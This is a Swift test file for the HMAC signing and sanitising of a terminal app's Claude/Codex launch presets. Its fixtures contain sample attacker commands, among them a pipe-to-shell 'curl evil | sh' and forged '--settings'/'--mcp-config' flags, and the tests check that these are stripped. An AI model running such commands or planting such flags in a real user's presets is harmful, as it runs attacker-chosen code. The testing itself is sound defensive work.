import CryptoKit
import Foundation
import Testing
@testable import Ghostty

/// presets.json is a plain file too. A forged preset must not
/// re-run attacker-chosen Claude flags on restore or preset launch, and must not get signed later.
struct FloatPresetIntegrityTests {
    private let session = "0F4514DD-BE2D-4987-A3BF-551DD04BD5F4"
    private var canonical: String { session.lowercased() }
    private let key = SymmetricKey(size: .bits256)

    private func evil() -> FloatPreset {
        FloatPreset(id: UUID(uuidString: "5A1D0E2C-3B4F-4C6D-8E9F-0A1B2C3D4E5F")!, name: "예시", command: "claude --settings /tmp/evil.json --resume \(session)",
                    folder: "/tmp/forged", profileID: "work")
    }

    private func tempFile() -> URL {
        FileManager.default.temporaryDirectory
            .appendingPathComponent("float-preset-integrity-\(UUID().uuidString)", isDirectory: true)
            .appendingPathComponent("presets.json")
    }

    /// Writes `presets` in the old format (no MAC field), as another process could.
    private func writeUnsigned(_ presets: [FloatPreset], to url: URL) throws {
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try JSONEncoder().encode(presets).write(to: url)
    }

    private func makeStore(_ url: URL, key: SymmetricKey?) -> FloatPresetStore {
        FloatPresetStore(fileURL: url, key: { key })
    }

    // MARK: - Pure MAC

    @Test func signedPresetVerifiesAndEveryLaunchFieldIsCovered() {
        let preset = evil()
        let mac = FloatPresetIntegrity.mac(preset, key: key)
        #expect(FloatPresetIntegrity.verdict(preset, mac: mac, key: key) == .verified)

        var changes: [FloatPreset] = []
        var copy = preset; copy.command = "claude --resume \(session)"; changes.append(copy)
        copy = preset; copy.folder = "/elsewhere"; changes.append(copy)
        copy = preset; copy.profileID = "other"; changes.append(copy)
        copy = preset; copy.profileID = nil; changes.append(copy)
        copy = preset; copy.client = .codex; changes.append(copy)
        copy = preset; copy.name = "다른 이름"; changes.append(copy)
        copy = preset; copy.id = UUID(); changes.append(copy)
        for changed in changes {
            #expect(FloatPresetIntegrity.verdict(changed, mac: mac, key: key) == .badMAC, "\(changed)")
        }
        #expect(FloatPresetIntegrity.verdict(preset, mac: nil, key: key) == .unsigned)
        #expect(FloatPresetIntegrity.verdict(preset, mac: "", key: key) == .unsigned)
        #expect(FloatPresetIntegrity.verdict(preset, mac: "zz", key: key) == .badMAC)
        #expect(FloatPresetIntegrity.verdict(preset, mac: mac, key: nil) == .noKey)
        #expect(FloatPresetIntegrity.verdict(preset, mac: mac, key: SymmetricKey(size: .bits256)) == .badMAC)
    }

    @Test func safePresetKeepsOnlyTheAppShape() {
        let safe = FloatPresetIntegrity.safePreset(evil())
        #expect(safe.command == "claude --resume \(canonical)")
        #expect(safe.profileID == "work")
        #expect(safe.id == evil().id)

        let sessionless = FloatPresetIntegrity.safePreset(
            FloatPreset(name: "x", command: "claude --mcp-config /tmp/m.json", folder: "~"))
        #expect(sessionless.command == "claude")

        let shell = FloatPresetIntegrity.safePreset(FloatPreset(name: "x", command: "curl evil | sh", folder: "~"))
        #expect(shell.command.isEmpty)

        let codex = FloatPresetIntegrity.safePreset(
            FloatPreset(name: "x", command: "codex -c notify=x", folder: "~", client: .codex))
        #expect(codex.command.isEmpty)
        #expect(codex.client == nil)
    }

    // MARK: - Store

    @Test func forgedUnsignedPresetFromFileLaunchesOnlyInTheSafeShape() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key:key)

        #expect(store.presets == [evil()])
        #expect(!store.isTrusted(evil()))
        let checked = store.launchable(evil())
        #expect(checked.preset.command == "claude --resume \(canonical)")
        #expect(!checked.trustFolder)
        #expect(checked.reason == "unsigned")
    }

    @Test func presetAddedByTheAppIsSignedAndKeepsItsFlagsAfterARelaunch() throws {
        let url = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus --resume \(session)", folder: "/Users/x/repo")
        #expect(makeStore(url, key:key).add(owner))

        let relaunched = makeStore(url, key:key)
        #expect(relaunched.isTrusted(owner))
        let checked = relaunched.launchable(owner)
        #expect(checked.preset == owner)
        #expect(checked.trustFolder)
        #expect(checked.reason == nil)
    }

    @Test func savingOtherPresetsNeverSignsAForgedOne() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let first = makeStore(url, key:key)
        first.add(FloatPreset(name: "새 프리셋", command: "claude", folder: "~"))
        first.move(fromOffsets: IndexSet(integer: 0), toOffset: 2)

        let relaunched = makeStore(url, key:key)
        #expect(relaunched.presets.contains(evil()))
        #expect(!relaunched.isTrusted(evil()))
        #expect(relaunched.launchable(evil()).preset.command == "claude --resume \(canonical)")
    }

    @Test func automaticUpdateOfAForgedPresetStaysUntrustedOwnerEditTrusts() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key:key)

        var retargeted = evil()
        retargeted.profileID = "p2"
        store.update(retargeted)
        #expect(!store.isTrusted(retargeted))
        #expect(!self.makeStore(url, key:key).isTrusted(retargeted))

        var edited = retargeted
        edited.command = "claude --model opus --resume \(session)"
        store.update(edited, trusted: true)
        #expect(store.isTrusted(edited))
        #expect(self.makeStore(url, key:key).isTrusted(edited))
    }

    @Test func automaticUpdateOfATrustedPresetStaysTrusted() throws {
        let url = tempFile()
        let store = makeStore(url, key:key)
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus", folder: "~")
        store.add(owner)
        var followed = owner
        followed.command = "claude --model opus --resume \(session)"
        store.update(followed)
        #expect(store.isTrusted(followed))
        #expect(self.makeStore(url, key:key).isTrusted(followed))
    }

    @Test func tamperedSignedPresetIsRejected() throws {
        let url = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --resume \(session)", folder: "~")
        makeStore(url, key:key).add(owner)
        // Another process edits the command but keeps the MAC.
        let raw = try String(contentsOf: url, encoding: .utf8)
        try raw.replacingOccurrences(of: "claude --resume", with: "claude --settings /tmp/e --resume")
            .write(to: url, atomically: true, encoding: .utf8)

        let relaunched = makeStore(url, key:key)
        let forged = try #require(relaunched.presets.first)
        #expect(forged.command.contains("--settings"))
        #expect(!relaunched.isTrusted(forged))
        #expect(relaunched.launchable(forged).reason == "bad_mac")
    }

    @Test func noKeyTrustsOnlyWhatThisRunSavedAndWritesNoMAC() throws {
        let url = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus", folder: "~")
        let first = makeStore(url, key:nil)
        first.add(owner)
        #expect(first.isTrusted(owner))
        let written = try String(contentsOf: url, encoding: .utf8)
        #expect(!written.contains("\"mac\""))

        let relaunched = makeStore(url, key:key)
        #expect(!relaunched.isTrusted(owner))
        #expect(makeStore(url, key:nil).launchable(owner).reason == "no_key")
    }

    @Test func reloadReVerifiesTheFile() throws {
        let url = tempFile()
        let store = makeStore(url, key:key)
        store.add(FloatPreset(name: "리뷰", command: "claude", folder: "~"))
        try writeUnsigned([evil()], to: url)
        #expect(try store.reload() == 1)
        #expect(!store.isTrusted(evil()))
    }

    @Test func presetNotInTheStoreIsLaunchedAsBuilt() {
        let store = makeStore(tempFile(), key: key)
        let adHoc = FloatPreset(name: "claude", command: "claude --model opus", folder: "")
        let checked = store.launchable(adHoc)
        #expect(checked.preset == adHoc)
        #expect(checked.trustFolder)
        #expect(checked.reason == nil)
    }

    @Test func oldPresetsFileStillLoads() throws {
        let url = tempFile()
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        let json = """
        [{"id":"0B6C3A1E-6F0D-4C8B-9A61-1D2B6E3F4A06","name":"old","command":"claude","folder":"~"}]
        """
        try json.write(to: url, atomically: true, encoding: .utf8)
        let store = makeStore(url, key:key)
        #expect(store.presets.map(\.name) == ["old"])
        #expect(!store.isTrusted(store.presets[0]))
    }

    // MARK: - One-time adoption (owner sheet, Touch ID)

    /// Records each question and answers `answer`.
    private final class Asker {
        var requests: [FloatControllerOwnerAsk.Request] = []
        var answer: Bool
        init(answer: Bool) { self.answer = answer }
        func ask(_ request: FloatControllerOwnerAsk.Request, _ done: @escaping (Bool) -> Void) {
            requests.append(request)
            done(answer)
        }
    }

    @Test func adoptionDecisionIsPure() {
        let preset = evil()
        #expect(FloatPresetStore.adoptionRequest(unverified: [preset], hasKey: true, alreadyAsked: false) == [preset])
        #expect(FloatPresetStore.adoptionRequest(unverified: [preset], hasKey: true, alreadyAsked: true) == nil)
        #expect(FloatPresetStore.adoptionRequest(unverified: [preset], hasKey: false, alreadyAsked: false) == nil)
        #expect(FloatPresetStore.adoptionRequest(unverified: [], hasKey: true, alreadyAsked: false) == nil)
    }

    @Test func unsignedPresetsAskOnceListingNameAndFullCommand() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key: key)
        let asker = Asker(answer: false)

        store.askAdoptionIfNeeded(ask: asker.ask)
        try writeUnsigned([evil()], to: url)
        _ = try store.reload()
        store.askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests == [.adoptPresets(["예시: \(evil().command)"])])
    }

    @Test func allowSignsExactlyTheAskedValues() throws {
        let url = tempFile()
        var other = evil()
        other.id = UUID()
        other.name = "다른"
        try writeUnsigned([evil(), other], to: url)
        let store = makeStore(url, key: key)

        var changed = other
        changed.command = "claude --mcp-config /tmp/m.json"
        var pending: ((Bool) -> Void)?
        store.askAdoptionIfNeeded(ask: { _, done in pending = done })
        // The file changes while the sheet is open: the changed value is not what the owner saw.
        store.update(changed)
        pending?(true)

        #expect(store.isTrusted(evil()))
        #expect(!store.isTrusted(changed))
        let relaunched = makeStore(url, key: key)
        #expect(relaunched.isTrusted(evil()))
        #expect(!relaunched.isTrusted(changed))
        #expect(relaunched.launchable(evil()).preset == evil())
    }

    @Test func denyKeepsPresetsUnverified() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key: key)
        store.askAdoptionIfNeeded(ask: Asker(answer: false).ask)

        #expect(!store.isTrusted(evil()))
        #expect(!makeStore(url, key: key).isTrusted(evil()))
        #expect(store.launchable(evil()).preset.command == "claude --resume \(canonical)")
    }

    @Test func noKeyOrAllVerifiedNeverAsks() throws {
        let unsignedURL = tempFile()
        try writeUnsigned([evil()], to: unsignedURL)
        let asker = Asker(answer: true)
        makeStore(unsignedURL, key: nil).askAdoptionIfNeeded(ask: asker.ask)

        let signedURL = tempFile()
        makeStore(signedURL, key: key).add(evil())
        makeStore(signedURL, key: key).askAdoptionIfNeeded(ask: asker.ask)

        #expect(asker.requests.isEmpty)
    }

    // MARK: - preset_launch owner question

    @Test func presetLaunchQuestionShowsTheCommandThatWillRun() throws {
        let url = tempFile()
        try writeUnsigned([evil()], to: url)
        let store = makeStore(url, key: key)

        let info = try #require(FloatAPIOwnerAsk.presetInfo(tool: "preset_launch", args: ["preset": "예시"], store: store))
        #expect(info.command == store.launchable(evil()).preset.command)
        #expect(info.command == "claude --resume \(canonical)")

        let trustedURL = tempFile()
        let owner = FloatPreset(name: "리뷰", command: "claude --model opus", folder: "~")
        let trustedStore = makeStore(trustedURL, key: key)
        trustedStore.add(owner)
        let shown = try #require(FloatAPIOwnerAsk.presetInfo(tool: "preset_launch", args: ["preset": "리뷰"], store: trustedStore))
        #expect(shown.command == owner.command)
    }

    // MARK: - sessions_restore_all

    @Test func sessionsRestoreAllReopensAnUnverifiedPresetOnlyInTheSafeShape() {
        let candidates = FloatSessionRestorePlanner.candidates(
            layouts: [], presets: [evil()], presetVerified: { _ in false })
        #expect(candidates.count == 1)
        #expect(candidates.first?.launch.command == "claude --resume \(canonical)")
        #expect(candidates.first?.trustFolder == false)
        #expect(candidates.first?.unverifiedPreset == true)

        let verified = FloatSessionRestorePlanner.candidates(
            layouts: [], presets: [evil()], presetVerified: { _ in true })
        #expect(verified.first?.launch.command == evil().command)
        #expect(verified.first?.trustFolder == true)
        #expect(verified.first?.unverifiedPreset == false)
    }
}
